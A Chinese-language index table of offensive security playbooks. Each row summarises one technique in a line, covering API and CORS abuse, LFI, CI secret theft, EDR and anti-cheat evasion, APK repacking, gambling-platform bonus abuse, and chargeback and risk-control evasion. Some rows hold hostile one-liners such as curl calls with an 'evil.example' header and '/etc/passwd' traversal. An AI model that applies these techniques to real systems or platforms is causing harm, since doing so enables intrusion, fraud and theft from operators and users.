| `api-sorting-and-filter-abuse.md` | high | 8.2 | 80,443 | 通用 | `sort=password` 能把密码哈希按字典序排出来；`filter[role][$ne]=user` 能把本应受限的查询扩成全表 |
| `api-versioning-and-shadow-api.md` | high | 7.8 | 80,443 | 通用 | 旧版本接口常挂在新鉴权中间件之外；用老 UA／老 version／灰度头把请求送进旧分支，再比对字段集与状态码 |
| `api-webhook-retry-abuse.md` | high | 7.9 | 80,443 | 通用 | 回调的"重试"就是免费的"重放"：同一个合法签名体反复投递，只要接收端没有幂等键就重复入账 |
| `apk-anti-tamper-bypass.md` | high | 7.2 | — | 通用（Android 7–16，含主流商业加 | 校验点清单里只要有一处"单点判定 + 本地缓存 + 明文退出"三件套齐全，重打包就跑得起来 |
| `apk-license-verification-bypass.md` | high | 7.3 | 443 | 通用 | 定位 isVip/checkLicense 的布尔返回点用 frida 改返回，或篡改本地订阅缓存/伪造结算回调 |
| `apk-repack-runnable.md` | high | 7.8 | — | 通用 | 重建＋重签＋装机一条链跑通即算过校验；命令：apksigner sign --ks my.keystore --out dist/patch |
| `apk-signature-scheme-v2v3.md` | high | 7.4 | — | 通用（v2 自 Android 7.0／v3 | 先看 `apksigner verify -v` 的 v1/v2/v3 三行是否同时 true，再看签名结论是服务端验还是客户端一句布尔 |
| `apk-so-injection-repack.md` | high | 7.4 | — | 通用 | apktool 反编译插 System.loadLibrary → 重打包重签，再绕过签名比对让重签包能启动并加载你的 so |
| `apk-static-triage-runnable.md` | high | 7.5 | — | 通用 | 五件套一次跑完拿 <PKG>／端点／证书指纹；命令：strings -n 6 <TARGET>.apk \| grep -Eo 'https |
| `apk-tls-pinning-bypass.md` | high | 7.5 | 443 | 通用（Android 5.0–16） | SSLContext.init / TrustManager / CertificatePinner 三处 hook 任一成功、Burp 见 |
| `archive-and-nested-container-abuse.md` | high | 8.4 | 80,443 | 通用 | 校验看外层、执行看内层——嵌套与改名让"通过校验的那份"和"被使用的那份"不是同一个文件 |
| `artifact-timeline-and-correlation.md` | high | 6.8 | — | 2026-11 | 先把每个源的时间拉到同一 UTC 基准并量化偏差，再按锚点（hash／账号／五元组／证书）做关联，单源时间线不下结论 |
| `attack-surface-management.md` | high | 7.5 | — | 2026-11 | 攻击面＝已知自有 + 影子资产 + 第三方挂靠三份清单之和；管理动作只有三个：每周期重测绘、只对差异告警、按可达性 × 数据面 × 认证状态 |
| `audit-log-integrity.md` | high | 7.6 | 80,443 | 2026-11 | 审计日志的价值只取决于事后能否证明它没被改过——写进去不算，能自证才算 |
| `av-edr-evasion-matrix.md` | high | 0.0 | — | 2026-11 | 把绕过拆成五个检测面（静态／动态／内存／内核／网络），每面只做最小必要规避；判据是"是否落地"与"是否告警"两个互相独立的事实 |
| `aws-lambda-invoke-abuse.md` | high | 8.1 | 443 | 通用 | 先只读拉 list-functions／get-function-configuration／get-policy／get-function |
| `aws-s3-and-policy-deep.md` | high | 8.6 | 443,80 | 通用（Object Ownership 默认 | 先只读摊平桶策略、桶／对象 ACL、BPA 四开关与 Object Ownership，再用 get-bucket-policy-statu |
| `baowang-agent-api-runnable.md` | high | 8.6 | 80,443 | 通用 | 用自己代理 token 打 /api/agent/team?agentId=<N> 顺序遍历，读他人下级与佣金汇总 |
| `baowang-agent-commission-reverse.md` | high | 8.6 | 80,443 | 通用 | 佣金 = 口径 × 费率 × 层级差，三处任一由客户端或下级决定，佣金就能自造 |
| `baowang-api-gateway-sitecode.md` | high | 8.0 | 80,443 | 任意 | 域名池里带 ytsource-api CNAME 的子域 = API 入口；请求带 siteCode 头即解锁 |
| `baowang-app-webview-bridge.md` | high | 8.6 | 80,443 | 2026-11 | 一个壳套 N 个站，桥只认"页面已加载"，任意投放页都能调起登录态、支付与上传 |
| `baowang-domain-pool-detection.md` | high | 7.2 | 80,443 | 2026-11 | 池域名是随机串猜不出，但 CNAME 链、证书 SAN 与注册特征会把整族站点连成一张可枚举的图 |
| `baowang-member-vip-rebate-abuse.md` | high | 8.3 | 80,443 | 2026-11 | 返水 = 基数 × 比例；只要"有效流水"口径与等级判定能被客户端或跨站数据影响，返水就是负抽水 |
| `baowang-version-and-update-channel.md` | high | 7.6 | 80,443 | 2026-11 | 版本接口决定客户端跑哪份代码；manifest 不签名、版本号由请求决定时，更新通道就是提权通道 |
| `baowang-white-label-onboarding.md` | high | 7.5 | 80,443 | 通用 | 入驻工单把"开新站"写成一条可重放的创建请求，默认值与权限模板就是被继承的越权面 |
| `bet-history-idor.md` | high | 8.6 | 80, 443 | 任意 | /api/bet/list?uid=  /api/report/bet |
| `bet-risk-control-evasion.md` | high | 7.8 | 80,443 | 2026 在野 | 风控四道闸（注册/下注限额、打码、设备、出款）逐道测；每道都有"判定维度"，换维度即过 |
| `betting-limit-and-risk-tier.md` | high | 7.7 | 80,443 | 通用 | 限额＝档位×口径×实时性，三者任一落在客户端或缓存里，限额就只是提示文案 |
| `bgp-and-hijack-basics.md` | high | 7.4 | 179,43,80,443 | 通用 | 用公共 BGP 视图与 RPKI 验证器判"该前缀有几个 origin、ROA 是否覆盖、上游是否过滤"，缺口处即可被宣告 |
| `bidding-and-auction-abuse.md` | high | 8.4 | 80,443 | 通用 | 出价接口的金额与单价、状态机是否允许出价、以及落槌时用的是哪一份价格快照 |
| `bonus-lock-and-release-abuse.md` | high | 8.0 | 80,443 | 通用 | 彩金入账那一刻必须是锁住的；只要锁定余额能下注或能提现，这套彩金就等于现金 |
| `bonus-wagering-requirement-abuse.md` | high | 7.8 | 80,443 | 通用 | 打码只算"流水"不算"净额"，就等于允许用低风险注单把彩金走成现金 |
| `bot-farm-and-account-nurturing-detection.md` | high | 7.6 | 80,443 | 2026 在野 | 养号把新号做出可信历史，识别点因此在行为序列熵与关联图谱连通分量，而不在单点规则 |
| `brand-abuse-detection-at-scale.md` | high | 6.8 | 80,443 | 2026-11 | 规模化不是多派人，而是把"生成候选 → 打分 → 排队 → 下架 → 回扫"做成可限速、可去重、可算吞吐的流水线 |
| `brand-protection-and-takedown.md` | high | 6.8 | 80,443 | 2026-11 | 发现按"域名→证书→应用→社媒→电话"五层铺，证据按"截图+时间戳+whois+证书指纹+录屏"五件套固定，下架按注册商→主机商→市场→搜索 |
| `browser-extension-abuse.md` | high | 7.9 | 80,443 | 通用 | 先看 manifest 的三座"桥"（页面→扩展、扩展→本机、扩展→页面），任一条放宽到 `*` 就是一键接管会话或本机命令执行 |
| `browser-storage-abuse.md` | high | 7.5 | 80,443 | 通用 | 会话凭据落在 localStorage／IndexedDB，而登出只清 cookie 时，一条子域 XSS 或一台共用终端就等于长期接管 |
| `business-logic-fuzzing-method.md` | high | 0.0 | 443,80,8080 | 2026-11 | 先把业务画成状态机并列出合法转换，再用"非法转换×参数语义×并发重放×双账号"四轴穷举；判据是状态、金额或条数发生不该发生的变化 |
| `cache-key-normalization-abuse.md` | high | 8.0 | 80,443 | 通用 | 归一化是"多个 URL 映射到一个键"的地方；键把不同身份的用户折叠到一起时，缓存就从加速器变成越权读取器 |
| `cache-poisoning-via-headers.md` | high | 8.4 | 80,443 | 通用 | 缓存键只有 scheme+host+path+query，凡是能让响应变化又不在键里的请求头，就是一个可写入共享缓存的入口 |
| `callback-url-ssrf.md` | high | 8.5 | 80, 443 | 任意 | 支付配置/回调 URL/代理推广链接检测 |
| `cdn-and-static-asset-integrity.md` | high | 8.1 | 80,443 | 通用 | 静态资源的信任只有两件事——字节没被改（SRI 与指纹）、域还归你（DNS 与边缘配置）；缺一件，引用一个 URL 就等于引用任意内容 |
| `cdn-and-waf-bypass-matrix.md` | high | 8.1 | 80, 443, 8080, 8443 | 通用 | 先用响应头与报错页定 WAF 厂商，再按矩阵挑变换手法，最后从历史 DNS／证书／邮件头找源站，用缓存键差异验证绕过是否生效 |
| `cdn-cache-key-abuse.md` | high | 8.2 | 80,443 | 通用 | 先测"响应随哪个输入变、而缓存键不变"，再把这条不一致变成投毒或欺骗；跨租户用键碰撞证明串站 |
| `cdn-origin-and-edge-abuse.md` | high | 8.6 | 80,443 | 通用 | CDN 只是替源站接客；源站认不出客人是不是 CDN，边缘改写的那几个头就是直通内网的钥匙 |
| `cdn-origin-runnable.md` | high | 7.5 | 80,443,53,25,587 | 通用（dig／whois／openssl／b | `dig +short <DOMAIN>` 拿边缘 IP → `whois`／`bgpview` 判归属是 CDN 段 → 从证书 SAN、 |
| `chargeback-and-scoring-evasion.md` | high | 7.4 | 80,443 | 通用 | 先按金额二分找阈值，再逐项变体定位被拦的维度，最后洗白该维度并压节奏 |
| `chargeback-evidence-and-dispute-abuse.md` | high | 7.6 | 80,443 | 通用 | 争议是一场有时限的证据竞赛，赢的一方往往只是材料更整齐、时间戳更早 |
| `chargeback-evidence-automation-abuse.md` | high | 8.1 | 80,443 | 通用 | 举证一旦自动化，模板里那个"物流单号"字段就成了可批量填充的空位 |
| `checkout-total-mismatch.md` | high | 8.0 | 80,443 | 通用 | 结算页算一遍、下单再算一遍，两遍用了不同输入，中间那条缝就是钱 |
| `ci-token-and-secret-exfil.md` | high | 8.8 | 80,443 | 通用 | 先翻构建日志与 artifact，再查缓存键可覆盖与 OIDC 信任策略的 sub 通配，最后用拿到的令牌回打云 |
| `client-communication-and-escalation.md` | high | 0.0 | — | 2026-11 | 高危发现 2 小时内走既定通道通报事实与影响，全程单一发言人口径统一；触发升级条件就逐级上报，绝不口头承诺结果 |
| `client-side-signature-forgery.md` | high | 8.1 | 80, 443 | 任意 | app.js 里抄出算法与 key，重算 sign |
| `cloud-audit-pipeline-attack.md` | high | 8.5 | 443 | 通用 | 查投递时间与事件选择器、汇聚桶的写权限与生命周期、SIEM 丢弃规则；判据是时间窗内"没有记录"而非"没有攻击" |
| `cloud-cost-abuse-and-billing-fraud.md` | high | 7.3 | 22,443,3333,5555,14444 | 2026-11 | 账单是最诚实的入侵检测：按服务维度的日环比先于任何告警暴露挖矿、代理与短信盗刷 |
| `cloud-function-and-webhook-integration.md` | high | 8.2 | 80,443 | 通用 | 云函数把"公网入口"与"事件入口"压进同一个 handler，任意人可 POST 的 URL 与任意人可拼的 JSON 之间只隔一次来源校验 |
| `cloud-logging-and-detection-evasion.md` | high | 8.2 | 443 | 通用 | 只读查 trail 状态与投递时间、事件选择器覆盖面、检测服务开关与告警动作，证明"某类动作不会留日志"即收口 |
| `composer-and-packagist.md` | high | 7.9 | 443 | 通用 | 只要 composer.json 里多一个 repositories 段或依赖多写一个 dev- 约束，解析就绕开归属校验，装到别人控制的包 |
| `consent-and-permission-abuse.md` | high | 7.3 | 80,443 | 通用 | 同意要能举证——scope 由谁决定、文案与真实能力是否一致、撤回是否即时失效，三处任一断链，授权就等于没有 |
| `container-image-hardening.md` | high | 0.0 | — | 2026-11 | 七道闸（最小基础镜像／非 root／只读根／去 shell／多阶段／扫描／签名）各配一条可观测判据，任何一条读不出值就算未加固 |
| `container-image-secrets-runnable.md` | high | 7.9 | 5000,443 | 通用 | `docker save <IMAGE>:<TAG> -o i.tar && tar -xf i.tar` 后逐层 `tar -xzf` 再 |
| `container-runtime-and-image-chain.md` | high | 8.6 | 2375,2376,5000,443,6443 | 通用 | 先判运行时版本与 cgroup 代际，再从 registry／镜像层里取密钥，最后看签名校验与 tag 是否可覆盖，只推导投毒条件不实际 p |
| `content-moderation-bypass.md` | high | 7.9 | 80,443 | 通用 | 模型看的是哪一段文本、命中阈值后进哪条队列、什么条件下转人工，三处差异就是绕过面 |
| `content-type-confusion.md` | high | 7.4 | 80,443 | 通用 | 传一个「字节是 HTML/SVG、声明是图片」的文件，看浏览器按哪种类型渲染，再看响应有没有 nosniff |
| `cors-misconfig-credential.md` | high | 8.1 | 80, 443 | 任意 | 反射 Origin 且 Allow-Credentials: true |
| `cors-misconfig-runnable.md` | high | 8.1 | 80,443 | 通用 | `curl -sI "<T>/api/user" -H 'Origin: https://evil.example'` 回 `ACAO: h |
| `cors-preflight-abuse.md` | high | 7.5 | 80,443 | 通用 | 预检是浏览器替服务端做的授权，判据只看三件事——回显了谁、是否带凭据、这份授权在浏览器里缓多久 |
| `coupon-code-enumeration.md` | high | 8.3 | 80, 443 | 任意 | /api/coupon/redeem  /api/promo/exchange |
| `cross-border-payment-and-currency-ops.md` | high | 7.7 | 80,443 | 2026 在野 | 套利空间 = 跨区价差 − 通道费 − 汇差 − 物流，判据就是把这项算成可观测的比值 |
| `cs-chat-export-unauth.md` | high | 8.4 | 80, 443 | 任意 | /api/cs/history/export  /api/im/sessions |
| `cs-im-ws-runnable.md` | high | 8.1 | 80,443 | 通用 | 用自己 token 建 wss 连接后把 subscribe 的 conversationId 换成他人值，看是否收到他人消息 |
| `cs-kpi-and-audit-abuse.md` | high | 7.3 | 80,443 | 2026-11 | KPI 的分母和分子都由客服侧的事件与时间戳算出——时间戳可写，KPI 就可造 |
| `cs-ticket-workflow-abuse.md` | high | 8.1 | 80,443 | 2026-11 | status 与 assignee 由请求体决定时，一线客服就能把待审批的补偿单直接改成已打款 |
| `csp-bypass-jsonp.md` | high | 8.0 | 80,443 | 通用 | 先读 CSP 头找"域名级信任"（JSONP／UGC／重定向），再找已签名脚本里的 gadget 与缺 base-uri 的相对路径劫持 |
| `csrf-transfer.md` | high | 8.0 | 80, 443 | 任意 | 关键操作缺 CSRF token 且 SameSite 未设 |
| `currency-and-fx-abuse.md` | high | 7.8 | 80,443 | 通用 | 把 currency 从强币换成 JPY/KRW 后金额不动，再改 fx_rate，最后打下单/结算两个时点 |
| `daily-reward-farming.md` | high | 7.8 | 80, 443 | 任意 | /api/activity/sign、/api/task/claim |
| `daixiadan-proxy-order-chain.md` | high | 7.6 | 443 | 2026 在野（威胁猎人 2026H1 实捕 | 逆向点餐小程序拿接口 → 用持有余额/券的真实会员账号模拟下单 → 手机自动化轮询支付 → 兑换码分销 |
| `data-classification-and-labeling.md` | high | 7.2 | 80,443 | 2026-11 | 分级只有落到"谁能读、谁能下载、能不能外发"三个动作上才算控制，标签本身不是控制 |
| `data-leak-monitoring-and-triage.md` | high | 7.5 | — | 2026-11 | 先证明"这是我们的数据"（3–5 行掩码样本 × 自家唯一字段），再谈规模；判据是字段名与发号规律，而非卖家文案 |
| `data-retention-and-deletion-abuse.md` | high | 7.4 | 80,443 | 通用 | 删除请求只在主库打了 deleted_at，缓存、备份、数仓、导出四份副本都还活着 |
| `ddos-response-runbook.md` | high | 8.0 | 80,443,53,123,8080 | 2026-11 | 首 30 秒只判两件事——打的是哪一层、是流量型还是状态型；5 分钟出第一个动作，10 分钟仍在定位就直接上最大能力清洗加降级，降级只保登录 |
| `deception-and-honeypot-ops.md` | high | 0.0 | 22,445,389,3389,8080,8443,3306 | 2026-11 | 蜜罐的价值不在"抓住谁"，而在"零业务用途的资产被访问"这一件事本身就足够定性；但前提是有台账、有白名单、有到期轮换 |
| `defense-brief-for-red-team-report.md` | high | 0.0 | 443,8080,22,445,3389,389 | 2026-11 | 报告是证据，简报是工单——每条发现落成一个控制点、一条检测规则、一种验证方法、一个 owner 与期限，否则它只会被称赞而不会被修 |
| `dependency-confusion.md` | high | 8.4 | 80,443 | 通用 | 从 package.json / requirements.txt 找出内部包名，在公网 registry 抢注同名高版本，等 CI 或开发 |
| `device-trust-and-attestation-bypass.md` | high | 8.0 | 80,443 | 通用 | 设备信任的标志常是一个可复制的字符串，而不是一次搬不走的证明——先看令牌拷到别的机器还灵不灵 |
| `discount-code-bruteforce.md` | high | 7.9 | 80,443 | 通用 | 6 位码 + 无速率限制 + 三种响应差异 = 一夜之间把全场折扣试出来 |
| `disk-and-image-forensics.md` | high | 7.0 | — | 2026-11 | 先做只读镜像并用双哈希锁死完整性，再用 mactime／plaso 建 UTC 时间线，删除项与容器层都要能还原到 inode 或 laye |
| `django-drf-permission-and-serializer.md` | high | 8.3 | 80, 443, 8000 | 任意 | GET /api/schema/ 或 /swagger.json；普通 token 打 ViewSet 的 retrieve/destroy |
| `dns-cache-poisoning.md` | high | 8.6 | 53/udp,53/tcp,853 | 通用 | 先量解析器的 TXID 与源端口熵，若可预测或固定，用伪造应答抢答一次不存在的子域并读回缓存 |
| `dns-rebinding-service.md` | high | 8.6 | 80,443,8080,5000,2375,9090,10250 | 通用 | 用自控域名在 TTL 0/1 下交替解析到攻击机与 127.0.0.1（或内网 IP），让校验看到白名单 IP、请求打到内网；判据是两次 d |
| `document-preview-ssrf.md` | high | 8.6 | 80,443,8012,8080 | 通用 | 预览服务就是「服务端浏览器 + 服务端下载器」；给它一个 URL，它就用内网身份去取——判据是目标侧看到的请求来自它 |
| `dom-based-data-exfil.md` | high | 7.6 | 80,443 | 通用 | 数据一旦进 DOM 就随时可读——判据落在"谁能读、读到了怎么送出去"，与有无 XSS 无关 |
| `dom-clobbering-gadgets.md` | high | 7.4 | 80,443 | 通用 | 找 innerHTML 渲染的用户字段（昵称/备注/工单），提交 <a id=x><a id=x name=y href=//attacke |
| `dom-xss-sinks-catalog.md` | high | 7.3 | 80,443 | 通用 | 从前端 bundle 里 grep sink 名，回溯能写入的 source（hash／query／postMessage／name／sto |
| `dos-family-matrix-2026.md` | high | 7.5 | 80,443,53,6379,3306 | 通用 | 十三族里挑"目标实际暴露的那一族"；判据统一为"服务端耗时/资源明显上升即停" |
| `download-idor-and-expiry.md` | high | 8.2 | 80,443 | 通用 | 下载接口的授权常绑在「会话」而不是「资源归属」；先换 id，再去签名，最后用过期与 Range 摸缓存旁路 |
| `email-security-gateway-bypass.md` | high | 8.1 | 25,465,587,443 | 通用 | 先判网关品牌与附件／链接策略，再用"沙箱解不开的容器 + 重写器追不上的跳转 + 齐套发件信誉"换一个收件箱落地判据 |
| `email-verification-bypass.md` | high | 8.1 | 80,443 | 通用 | 验证链接只要不绑"邮箱字符串＋一次性＋短时效"三件套，等于没验证 |
| `encoding-confusion-matrix.md` | high | 8.2 | 80,443 | 通用 | 编码混淆的本质是多层用不同字符集、不同解码次数；每一层都"没错"，差异本身就是绕过 |
| `enterprise-identity-onboarding-abuse.md` | high | 8.3 | 80,443 | 通用 | 身份从创建到删除的每一步都能被外部触发，最弱的两步永远是"邀请"和"删除" |
| `etl-and-data-pipeline-abuse.md` | high | 8.2 | 8080,12345,8443,11000,8081,8088 | 通用 | 先看调度器 Web 是否默认口令（Airflow admin/admin、DS admin/dolphinscheduler123），再读  |
| `export-file-read.md` | high | 8.6 | 80, 443 | 任意 | /api/report/export?file=../../../../etc/passwd |
| `extension-message-abuse.md` | high | 8.0 | 80,443 | 通用 | 扩展把"页面能发来的消息"当成可信输入时，一条 postMessage 就能借它的 host 权限跨站取数、读 cookie、调本机进程 |
| `faka-site-reset-surface.md` | high | 7.5 | 80,443 | 2024–2026 在野 | /login /register /login/retpwd /forget/sms /captcha |
| `fastapi-starlette-pentest.md` | high | 7.8 | 80, 443, 8000, 8080 | FastAPI 0.100+ / Starl | GET /openapi.json、/docs、/healthz；POST /api/*/login 看 422；路由级 Depends 审 |
| `feature-flag-and-config-abuse.md` | high | 8.1 | 80,443 | 2026-11 | 开关关的是界面，接口开着——所有「关闭的功能」都还在跑 |
| `file-integrity-and-upload-chain.md` | high | 8.2 | 80,443 | 通用 | 上传的安全点在于"字节经过几次改写、每次由谁校验、读回来的还是不是同一份"，与能否传上去无关 |
| `file-read-via-protocol.md` | high | 8.2 | 80,443 | 通用 | 用户输入只要进了 include 或 file_get_contents 或 curl 的 URL 位，协议前缀就把"读一个页面"变成"读服 |
| `file-upload-race-and-overwrite.md` | high | 8.2 | 80,443 | 通用 | 检查与落盘是两次独立动作，中间的窗口与最终 key 的归属，决定谁能覆盖谁的文件 |
| `frida-hook-runnable.md` | high | 7.0 | 27042 | 通用（frida 16.x／Android  | 设备侧 frida-server 起好后 frida-ps -U \| grep <PKG> 出行即通，起手 frida -U -f <PK |
| `gambling-cps-affiliate-fraud.md` | high | 7.6 | 80,443 | 通用 | 分销的本质是"归因"，归因能改就能自刷；佣金结算能改就能套利 |
| `gambling-live-dealer-abuse.md` | high | 8.4 | 80,443 | 2026-11 | 真人桌的公平性只由三件事托底——截止到开牌之间的状态机、限红在服务端、录像时间轴能对上注单 |
| `gambling-retention-bonus-abuse.md` | high | 7.9 | 80,443 | 2026 在野 | 四类留存活动的互斥关系一旦缺失，双边对冲就能把"回馈"变成无风险收益 |
| `game-anticheat-kernel-bypass.md` | high | 7.9 | — | 2025–2026 | 反作弊靠内核回调+句柄保护建墙；外挂的对抗是"绕过回调/换 CR3/剥离句柄"三选一 |
| `game-cheat-five-vectors.md` | high | 7.8 | — | 2025–2026 | 五条独立通道——内存、网络、渲染、检测对抗、时间；哪条没被服务端覆盖，哪条就是缺口 |
| `game-economy-and-gold-farming.md` | high | 7.8 | 80,443 | 2026 在野 | 打金收益来自"产出效率 × 变现汇率"，防守要同时压产出配额与抬高交易摩擦 |
| `gcp-iam-and-workload-identity.md` | high | 8.2 | 443 | 通用 | 先把项目与上级资源树的 binding 摊平，再验 SA 密钥是否存在、WIF 的 principalSet 是否通配、组织策略三条约束是否 |
| `gift-card-and-coupon-stacking.md` | high | 7.7 | 80,443 | 通用 | 券的"互斥"若只在前端判断，就全部塞进去；再配合分单/回冲放大 |
| `git-submodule-abuse.md` | high | 8.0 | 443 | 通用 | 仓库根目录里的 .gitmodules 可被任意 PR 修改，CI 里一行 recursive 就等于把它当成了构建脚本 |
| `github-actions-runnable.md` | high | 8.1 | 443 | 通用 | 有 PAT 先 gh auth status 与 gh api /repos/<OWNER>/<REPO>/actions/secrets， |
| `github-oidc-runnable.md` | high | 8.0 | 443 | 通用 | workflow 里 `curl -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_T |
| `github-recon-secret-hunting.md` | high | 7.5 | 443 | 任意 | api.github.com 组织/成员/仓库 → /search/code dork → clone 后 git log -p 全历史 → |
| `graphql-abuse-matrix.md` | high | 8.7 | 80,443 | 通用 | introspection 关掉也能靠字段建议报错猜 schema；拿到 schema 后用 alias 批量爆破，再沿 node(id:) |
| `graphql-and-grpc-deep.md` | high | 8.4 | 80,443 | 通用 | 持久查询白名单与传输层批处理是限流／审计的裂缝，gRPC 的鉴权又压在可伪造的 metadata 上；两边都靠"同一逻辑的两种入口做差分"验 |
| `graphql-persisted-query-abuse.md` | high | 8.3 | 80,443 | 通用 | 白名单只在"注册通道"生效时最危险——hash 命中放行、hash 未命中回退自由执行，绕过成本是一行参数 |
| `grpc-proxy-abuse.md` | high | 8.1 | 443,8080,9090,50051 | 通用 | 网关在 HTTP 侧鉴权、内层 gRPC 只转发 metadata；把身份塞进 metadata 或整体换成 grpc-web-text 的 |
| `grpc-reflection.md` | high | 7.9 | 80,443 | 通用 | 反射一开，服务名、方法、字段号与枚举全在一条流里吐出来，proto 等于源码；剩下的工作只是按 metadata 鉴权模型选一条能过的路 |
| `h2c-smuggling.md` | high | 8.1 | 80,8080,8000,443 | 通用 | 用 `Upgrade: h2c` 把一条连接升级成 h2 隧道，让升级后的任意 :path 绕过只作用于首个请求的边缘访问控制 |
| `helm-and-chart-abuse.md` | high | 8.4 | 443,8080,8443 | 通用 | 先读 values 与 helm get values 找明文密钥，再判 chart 仓库能否匿名发布与依赖是否锁版本，最后看 hook 与 |
| `host-header-runnable.md` | high | 8.1 | 80,443 | 通用 | `curl -s "<T>/password/forgot" -H 'Host: evil.example' -H 'X-Forwarded |
| `hpp-crlf-smuggling.md` | high | 8.2 | 80,443 | 通用 | 同名参数在 WAF 与后端取值口径差异时打穿过滤；%0d%0a 落进 Location/Set-Cookie 就变响应头注入与缓存投毒 |
| `http-header-injection-and-response-splitting.md` | high | 8.6 | 80,443 | 通用 | 用户输入被拼进响应头时，CR/LF 的任意一种表示（含折叠续行）都能改写后续头与 body，落到缓存即成全站投毒 |
| `http-method-and-override-abuse.md` | high | 8.3 | 80,443 | 通用 | 鉴权、限流、WAF 常按"方法＋路径"写规则，而方法本身有多个可写入口，改法不改路径即绕过 |
| `identity-governance-and-access-review.md` | high | 7.5 | 443,389,636,8080 | 2026-11 | 身份治理只有三个数字——孤儿率、超权率、复核闭环率，其余都是流程表演 |
| `im-bot-and-auto-reply-abuse.md` | high | 7.5 | 80,443 | 2026-11 | 机器人是"带写权限的账号"，话术是"服务端模板"，转人工是"队列决策"——三处都不该由客户端说了算 |
| `im-cs-social-engineering.md` | high | 8.2 | 80,443 | 2026-11 | 冒充客服能成的关键不是话术，而是"看起来在同一套系统里"——域名、工单号、会话上下文、收款户名四件套 |
| `im-group-and-broadcast-abuse.md` | high | 7.8 | 80,443 | 2026-11 | 建群拉人只校验"已登录"，成员表与漫游历史就能把全站用户和聊天记录一起导走 |
| `im-websocket-unauth.md` | high | 8.2 | 80, 443 | 任意 | ws://host/ws 无 token 直接订阅 room |
| `image-proxy-and-hotlink-abuse.md` | high | 7.5 | 80,443 | 通用 | 图片代理把"取哪张图"交给用户，又常挂在主域下——一次响应类型失控就是同域 HTML 直出，一次缓存键缺失就是全站换图 |
| `incident-response-playbook.md` | high | 0.0 | 443,3306,6379,22 | 2026-11 | 先停增量（自动发货／通道／接口）再谈取证，用"有交付无收款"的对账差集定损，最后按泄露面轮换密钥并补验签；判据是差集不再增长且伪造回调被拒 |
| `infrastructure-as-code-abuse.md` | high | 8.4 | 443,80 | 通用 | 先找 CI 里的 plan 产物与 values 文件，再判 state 后端与锁表的写权限，最后看 chart／模板是否把可控变量当代码执 |
| `internal-pivot-and-tunnel.md` | high | 8.2 | 22,80,443,53,445,3389,8080 | 通用 | 先判出网能力（TCP/DNS/ICMP 哪条通），再选隧道形态，判据是从外网侧能直接访问只有内网可达的端口 |
| `invitation-and-tenant-join-abuse.md` | high | 7.8 | 80,443 | 通用 | 邀请是把外部身份拉进租户并赋角色，目标域、角色、租户三处只要有一处听请求体的，就能自邀进管理员 |
| `invitation-code-predictability.md` | high | 7.2 | 80,443 | 通用 | 邀请码只要不随机、不签名、可预检，就等于一张可枚举的公开名单 |
| `invite-referral-selfdealing.md` | high | 8.0 | 80, 443 | 任意 | /api/user/invite 或注册时的 inviteCode |
| `invoice-and-billing-logic-abuse.md` | high | 8.1 | 80,443 | 通用 | 先改开票金额试额度，再改税率试税码来源，最后用红冲重开把额度做成循环 |
| `invoice-refund-tax-abuse.md` | high | 8.0 | 80,443 | 通用 | 退款只是改了订单，红冲才改税——退款不红冲，同一笔支出就被抵扣两次 |
| `ios-app-attest-bypass.md` | high | 7.1 | 443 | 通用（App Attest 需 iOS 14 | 服务端只要在"链没验到 Apple 根／nonce 未绑定挑战／counter 未单调"三处缺一处，attestation 就退化成客户端自 |
| `ios-dynamic-runnable.md` | high | 7.6 | 443 | 通用（越狱 iOS 14–18） | objection 挂上后能 dump 钥匙串且明文出海即成立；命令：objection -g <BID> explore -s "ios  |
| `ios-ipa-inspection-and-repack.md` | high | 7.6 | — | 通用（iOS 14–18，含 rootles | IPA 的三条链决定能否安装、装了能做什么——签名链（谁签的）、授权链（entitlements 是否被 profile 覆盖）、设备链（U |
| `jwt-claim-and-scope-abuse.md` | high | 8.2 | 80,443 | 通用 | 签名通过只证明"谁签的"，声明校验才决定"能干什么"；打的是资源服务器少校验的那几个字段 |
| `jwt-none-and-weak-key.md` | high | 8.1 | 80, 443 | 任意 | - 请求头 Authorization: Bearer eyJ...，或 Cookie token=； |
| `k8s-admission-bypass.md` | high | 8.1 | 443,6443,10250 | 通用（1.25 起 PSP 移除，PSA 与 | 先读 webhook 的 failurePolicy／matchPolicy／rules／namespaceSelector 与各 ns 的 |
| `k8s-rbac-enum-runnable.md` | high | 8.0 | 6443,10250 | 通用 | `kubectl auth can-i --list -n <NS>` 列出全部动词，出现 `*` 或 `escalate`／`bind`  |
| `kerberoasting-and-asrep.md` | high | 8.1 | 88,389,636,445,3268 | 通用（Windows Server 2008 | LDAP 拉全量 SPN 与 UAC 含 4194304 的账号，一次请求取回票据即离线爆破，判据是 hashcat 出明文后用该口令登录成 |
| `kubernetes-secrets-and-etcd-encryption.md` | high | 8.4 | 2379,2380,6443 | 通用 | 先看 apiserver 有没有挂加密配置、再看谁能 list secrets、最后查 etcd 快照是否流到公共位置；判据是快照里能否直接 |
| `kyc-data-broker-market.md` | high | 8.3 | 80,443 | 2026 在野 | 一份"能过脸"的材料按通过率定价、按次租用，平台侧只剩证件复用与设备关联两道能查的闸 |
| `ldap-and-ad-runnable-commands.md` | high | 8.8 | 389, 636, 88, 445, 5985, 3268 | 通用；LAPS／gMSA／委派属性随域功能级 | ldapsearch -x -H ldap://<TARGET>:389 -s base -b '' '(objectClass=*)' n |
| `leak-site-monitoring.md` | high | 7.5 | — | 2026-11 | 泄露站监控的产出是"这条披露处于哪个阶段、还剩多少时间、我方是否在内"，据此决定今天通报还是本周通报 |
| `lfi-runnable.md` | high | 8.1 | 80,443 | 通用 | `curl -s "<T>/index.php?page=../../../../etc/passwd"` 回 `root:x:0:0` 即 |
| `license-keygen-playbook.md` | high | 8.1 | 443 | 通用 | 先判授权类型（离线对称 / 离线非对称 / 在线校验 / 混合），再按类型选"绕"还是"仿" |
| `linux-audit-and-edr-evasion.md` | high | 7.4 | 514,6514,8080,443 | 2026-11 | 先判审计面"规则全／不丢事件／送得出去"三段，再判 eBPF agent 是否只看到容器看不到宿主，最后用 CONFIG_CHANGE 与丢 |
| `linux-capabilities-and-namespace.md` | high | 8.4 | — | 通用（重点 kernel 5.11–6.8  | cap 是「root 被切成 40 份」后的实际权限；判据是有效集里有哪几位、文件 cap 挂在谁身上、userns 是否放行——三者决定能 |
| `linux-ebpf-and-tracepoint.md` | high | 7.8 | — | 通用（内核 5.4–6.12；5.8+ 引入 | 权限只看四项——unprivileged_bpf_disabled、perf_event_paranoid、CapEff 是否含 cap_b |
